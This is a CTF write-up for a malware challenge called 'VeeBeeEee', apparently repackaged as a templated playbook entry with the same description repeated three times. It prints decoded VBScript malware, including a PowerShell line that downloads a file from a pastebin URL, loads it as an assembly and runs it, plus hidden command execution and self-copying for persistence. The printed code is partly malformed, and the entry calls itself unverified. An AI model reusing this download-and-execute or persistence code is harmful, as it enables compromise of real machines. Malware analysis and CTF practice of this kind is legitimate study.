# VeeBeeEee (malware, 764 solves, 50 points)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-222A7C0E95C69C13`
> Repository: JoanneBiltz/CTF-Writeups
> Original path: temp/malware_veebeeeee/README.md
> Source: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/malware_veebeeeee/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The file has no extension. Opened in mousepad and see the file is partially UTF-8 and partially ANSI_X3.4-1986. I used Cyberchef to decode the text using Microsoft Script Decoder. Remove all of the excess stuff from the file and it looks like normal code. Follow the logic of the code and you get:

## Concept

The file has no extension. Opened in mousepad and see the file is partially UTF-8 and partially ANSI_X3.4-1986. I used Cyberchef to decode the text using Microsoft Script Decoder. Remove all of the excess stuff from the file and it looks like normal code. Follow the logic of the code and you get:

## Objective

Reproduce the documented solution for VeeBeeEee (malware, 764 solves, 50 points) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

file, cyberchef

## Phases

### exploitation: Solution

The file has no extension. Opened in mousepad and see the file is partially UTF-8 and partially ANSI_X3.4-1986. I used Cyberchef to decode the text using Microsoft Script Decoder. Remove all of the excess stuff from the file and it looks like normal code. Follow the logic of the code and you get:

**Expected:** powershell $f='C:\Users\Public\Documents\July.htm';

if (!(Test-Path $f)){Invoke-WebRequest https://pastebin.com/raw/SiYGwwcz' -outfile $f  };

PathString = SObject.NameSpace(7).Self.Path  "/"  WScript.ScriptName
[System.Reflection.Assembly]::loadfile($f);
[WorkArea.Work]::Exe()

Sub CollectThenReplace(First, Second , Third , Fourth , Fifth)
Temp = First + Second + Third + Fourth + Fifth
Code = Replace(Temp , "" , "" )
End Sub

Return = Object.Run(Code, 0, true)

WScript.Sleep(50000)
For i = 1 To 5
if i = 5 Then
Paste(SPath)
End if
Next
Sub Paste(RT)
FObject.CopyFile RT,PathString
End Sub

## Source

- Repository: `JoanneBiltz/CTF-Writeups`
- Path: `temp/malware_veebeeeee/README.md`
- Commit: `e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c`
- URL: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/malware_veebeeeee/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
